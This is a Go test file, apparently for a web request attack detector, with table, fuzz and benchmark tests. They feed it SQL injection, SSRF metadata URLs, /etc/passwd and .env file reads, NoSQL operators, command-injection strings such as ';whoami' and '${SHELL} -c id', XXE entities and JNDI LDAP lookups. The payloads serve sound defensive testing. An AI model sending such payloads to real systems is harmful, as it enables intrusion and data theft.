		{"SQL conditional sleep", detectionInput{RawQuery: "id=1 AND SLEEP(5)"}, "SQL Injection", confidenceMedium},
		{"SQL scalar subquery", detectionInput{RawQuery: "id=1 AND (SELECT COUNT(*) FROM users)>0"}, "SQL Injection", confidenceMedium},
		{"SQL decimal operands", detectionInput{RawQuery: "id=1 OR 1.0=1.0"}, "SQL Injection", confidenceMedium},
		{"SQL exponent operand", detectionInput{RawQuery: "id=1 OR 1e0"}, "SQL Injection", confidenceMedium},
		{"spaced short URL parameter", detectionInput{RawQuery: "u = 2130706433"}, "SSRF", confidenceMedium},
		{"special network target", detectionInput{RawQuery: "url=http://192.0.0.192/latest/meta-data/"}, "SSRF", confidenceMedium},
		{"zero network target", detectionInput{RawQuery: "url=http://0.1.2.3/"}, "SSRF", confidenceHigh},
		{"decoded JSON file", detectionInput{Body: `{"x":"\u002fetc\u002fpasswd"}`, Header: http.Header{"Content-Type": {"application/json"}}}, "LFI/RFI", confidenceHigh},
		{"Unicode file", detectionInput{Body: string(encodeUTF16Fixture("/etc/passwd", binary.LittleEndian, true))}, "LFI/RFI", confidenceHigh},
		{"cookie file", detectionInput{Header: http.Header{"Cookie": {"session=/etc/passwd"}}}, "LFI/RFI", confidenceHigh},
		{"environment file", detectionInput{RawQuery: "x=.env"}, "LFI/RFI", confidenceHigh},
		{"Windows boot file", detectionInput{RawQuery: "file=C:/boot.ini"}, "LFI/RFI", confidenceHigh},
		{"JSON parameter NoSQL", detectionInput{RawQuery: `filter={"$where":"this.x"}`}, "NoSQL Injection", confidenceHigh},
		{"encoded cookie NoSQL", detectionInput{Header: http.Header{"Cookie": {"filter=" + base64.StdEncoding.EncodeToString([]byte(`{"$where":"this.x"}`))}}}, "NoSQL Injection", confidenceHigh},
		{"Unicode NoSQL", detectionInput{Body: string(encodeUTF16Fixture(`{"$where":"this.x"}`, binary.LittleEndian, true))}, "NoSQL Injection", confidenceHigh},
		{"multipart JSON NoSQL", multipartDetectionFixture(t, "a.bin", `{"$where":"this.x"}`), "NoSQL Injection", confidenceHigh},
		{"update NoSQL", detectionInput{Body: `{"$set":{"role":"admin"}}`}, "NoSQL Injection", confidenceMedium},
		{"short Base64", detectionInput{RawQuery: "q=O2lk"}, "Command Injection", confidenceMedium},
		{"deep Base64", detectionInput{RawQuery: "q=" + repeatedlyEncodeBase64("1 union select", 15)}, "SQL Injection", confidenceHigh},
		{"mixed Base64 escapes", detectionInput{Body: base64.StdEncoding.EncodeToString([]byte(repeatedlyEscapeQuery(encodedSQL, 2)))}, "SQL Injection", confidenceHigh},
		{"HTML query Base64", detectionInput{RawQuery: "q=" + fmt.Sprintf("&#%d;", encodedSQL[0]) + encodedSQL[1:]}, "SQL Injection", confidenceHigh},
		{"absolute executable path", detectionInput{RawQuery: "q=x; /tmp/pwn"}, "Command Injection", confidenceMedium},
		{"shell environment command", detectionInput{RawQuery: "q=x;${SHELL} -c id"}, "Command Injection", confidenceHigh},
		{"HTML wrapped Base64", detectionInput{Header: http.Header{"User-Agent": {fmt.Sprintf("&#%d;", encodedSQL[0]) + encodedSQL[1:]}}}, "SQL Injection", confidenceHigh},
		{"literal Base64 plus", detectionInput{RawQuery: "q=" + plusToken}, "XSS", confidenceHigh},
		{"encoded active document", detectionInput{Body: base64.StdEncoding.EncodeToString([]byte(activeDocument))}, "XSS", confidenceHigh},
		{"SQL escape without header", detectionInput{Body: `{"u":"admin\u0027 OR 1=1 --"}`}, "SQL Injection", confidenceHigh},
		{"XML escape with plain text header", detectionInput{Body: `{"xml":"<!ENTITY x SYSTEM \u0022file:///etc/passwd\u0022>"}`, Header: http.Header{"Content-Type": {"text/plain"}}}, "XML Entity", confidenceHigh},
		{"JSON array Base64 command without header", detectionInput{Body: `["` + base64.StdEncoding.EncodeToString([]byte(";whoami")) + `"]`}, "Command Injection", confidenceHigh},
	}
	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			found := detectAttacks(test.input)
			for _, item := range found {
				if item.AttackType == test.attackType {
					if item.Confidence != test.confidence || item.Source == "" || item.Sample == "" {
						t.Fatalf("detection = %+v", item)
					}
					return
				}
			}
			t.Fatalf("missing %s in %+v", test.attackType, found)
		})
	}
}

// Stop detection when the request is cancelled
func TestDetectionHonorsCancellation(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if found := detectAttacksContext(ctx, detectionInput{RawQuery: "q=" + url.QueryEscape(strings.Repeat("1 union select ", 1000))}); len(found) != 0 {
		t.Fatalf("cancelled detection = %+v", found)
	}
}

// Detect XML entities in uploaded text files
func TestMultipartTextUploadDetection(t *testing.T) {
	var body bytes.Buffer
	writer := multipart.NewWriter(&body)
	part, err := writer.CreateFormFile("document", "document.xml")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := part.Write([]byte(`<!DOCTYPE x [<!ENTITY x SYSTEM "file:///etc/passwd">]><x>&x;</x>`)); err != nil {
		t.Fatal(err)
	}
	if err := writer.Close(); err != nil {
		t.Fatal(err)
	}
	found := detectAttacks(detectionInput{Body: body.String(), Header: http.Header{"Content-Type": {writer.FormDataContentType()}}})
	for _, item := range found {
		if item.AttackType == "XML Entity" && item.Confidence == confidenceHigh {
			return
		}
	}
	t.Fatalf("missing XML detection in %+v", found)
}

// Preserve late payloads in sample snippets after long prefixes and expansion
func TestDetectionSampleOffsetPreservesLatePayloads(t *testing.T) {
	tests := []struct {
		name       string
		input      detectionInput
		attackType string
		confidence confidence
		wantSample string
		ignoreCase bool
	}{
		{
			name:       "expanded uppercase JNDI",
			input:      detectionInput{Path: "/", RawQuery: "q=" + strings.Repeat("a", 300) + "${${upper:j}${upper:n}${upper:d}${upper:i}:ldap://127.0.0.1/a}"},
			attackType: "JNDI Injection",
			confidence: confidenceHigh,
			wantSample: "jndi:ldap://127.0.0.1/a",
			ignoreCase: true,
		},
		{
			name:       "expanded uppercase bare JNDI",
			input:      detectionInput{Path: "/", RawQuery: "q=" + strings.Repeat("a", 300) + " ${upper:j}ndi:ldap://127.0.0.1/a"},
			attackType: "JNDI Injection",
			confidence: confidenceHigh,
			wantSample: "jndi:ldap://127.0.0.1/a",
			ignoreCase: true,
		},
		{
			name:       "late bare JNDI",
			input:      detectionInput{Path: "/", RawQuery: "q=" + strings.Repeat("a", 300) + " jndi:ldap://127.0.0.1/a"},
			attackType: "JNDI Injection",
			confidence: confidenceMedium,
			wantSample: "jndi:ldap://127.0.0.1/a",
		},
		{
			name: "late XInclude in XML body",
			input: detectionInput{
				Path:   "/",
				Body:   "<root>" + strings.Repeat("a", 300) + `<xi:include href="file:///etc/passwd" parse="text"/></root>`,
				Header: http.Header{"Content-Type": {"application/xml"}},
			},
			attackType: "XML Entity",
			confidence: confidenceHigh,
			wantSample: "<xi:include",
		},
		{
			name: "late XInclude in JSON body",
			input: detectionInput{
				Path:   "/",
				Body:   `{"xml":"` + strings.Repeat("a", 300) + `<xi:include href=\"file:///etc/passwd\" parse=\"text\"/>"}`,
				Header: http.Header{"Content-Type": {"application/json"}},
			},
			attackType: "XML Entity",
			confidence: confidenceHigh,
			wantSample: "<xi:include",
		},
	}
	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			found := detectAttacks(test.input)
			for _, item := range found {
				if item.AttackType != test.attackType {
					continue
				}
				if item.Confidence != test.confidence {
					t.Fatalf("confidence = %q, want %q", item.Confidence, test.confidence)
				}
				sample := item.Sample
				if test.ignoreCase {
					sample = strings.ToLower(sample)
				}
				if !strings.Contains(sample, test.wantSample) {
					t.Fatalf("sample = %q, missing %q", item.Sample, test.wantSample)
				}
				return
			}
			t.Fatalf("missing %s in %+v", test.attackType, found)
		})
	}
}

// Fuzz decoding limits and UTF8 validity
func FuzzDetectionDecoding(f *testing.F) {
	for _, seed := range []string{"", "%252fetc%252fpasswd", "&#x3c;script&#x3e;", "data:text/html;base64,PHNjcmlwdD4=", "\xff\x00", strings.Repeat("%25", maxDetectionSourceSize)} {
		f.Add(seed, true)
	}
	f.Fuzz(func(t *testing.T, value string, plusAsSpace bool) {
		value = value[:min(len(value), maxDetectionSourceSize)]
		variants, xssVariants := decodeFieldVariants(context.Background(), "", value, plusAsSpace)
		for _, group := range [][]string{variants, xssVariants} {
			if len(group) > maxNormalizationVariants {
				t.Fatalf("variant count = %d", len(group))
			}
			for _, variant := range group {
				if len(variant) > maxCanonicalSourceSize || !utf8.ValidString(variant) {
					t.Fatalf("invalid canonical variant of %d bytes", len(variant))
				}
			}
		}
	})
}

// Fuzz end-to-end detection invariants across request fields
func FuzzDetectAttacks(f *testing.F) {
	f.Add("/", "q=1+OR+1=1", "", "example.test", "")
	f.Add("/api/v1/auth", "", `{"u":"' OR 1=1 --"}`, "localhost", "application/json")
	f.Add("/", "", `<!ENTITY x SYSTEM "file:///etc/passwd">`, "localhost", "application/xml")
	f.Add("/", "q=${${upper:j}ndi:ldap://127.0.0.1/a}", "", "localhost", "")
	f.Fuzz(func(t *testing.T, path, rawQuery, body, host, contentType string) {
		input := detectionInput{
			Path:     path[:min(len(path), maxDetectionSourceSize)],
			RawQuery: rawQuery[:min(len(rawQuery), maxDetectionSourceSize)],
			Body:     body[:min(len(body), maxRequestBodySize)],
			Host:     host[:min(len(host), maxEventFieldSize)],
		}
		if contentType != "" {
			input.Header = http.Header{"Content-Type": {contentType[:min(len(contentType), maxEventFieldSize)]}}
		}
		detections := detectAttacks(input)
		seen := make(map[string]struct{}, len(detections))
		for _, item := range detections {
			if _, exists := seen[item.AttackType]; exists {
				t.Fatalf("duplicate attack type %q", item.AttackType)
			}
			seen[item.AttackType] = struct{}{}
			if item.Confidence != confidenceHigh && item.Confidence != confidenceMedium {
				t.Fatalf("invalid confidence %q", item.Confidence)
			}
			if len(item.Sample) > maxBodySnippetSize || !utf8.ValidString(item.Sample) {
				t.Fatalf("invalid sample length=%d valid=%t", len(item.Sample), utf8.ValidString(item.Sample))
			}
		}
	})
}

// Benchmark detection across benign and malicious requests
func BenchmarkDetectAttacks(b *testing.B) {
	inputs := []detectionInput{
		{Path: "/products", RawQuery: "category=tools&page=2", Body: `{"filter":"active"}`, Header: http.Header{"Content-Type": {"application/json"}}},
		{Path: "/api/v1/auth", RawQuery: "q=1%20UNION%20SELECT%20password%20FROM%20users", Body: `{"cmd":"whoami","url":"http://169.254.169.254/latest"}`, Header: http.Header{"User-Agent": {"${jndi:ldap://127.0.0.1/a}"}}},
	}
	b.ReportAllocs()
	index := 0
	for b.Loop() {
		_ = detectAttacks(inputs[index%len(inputs)])
		index++
	}
}
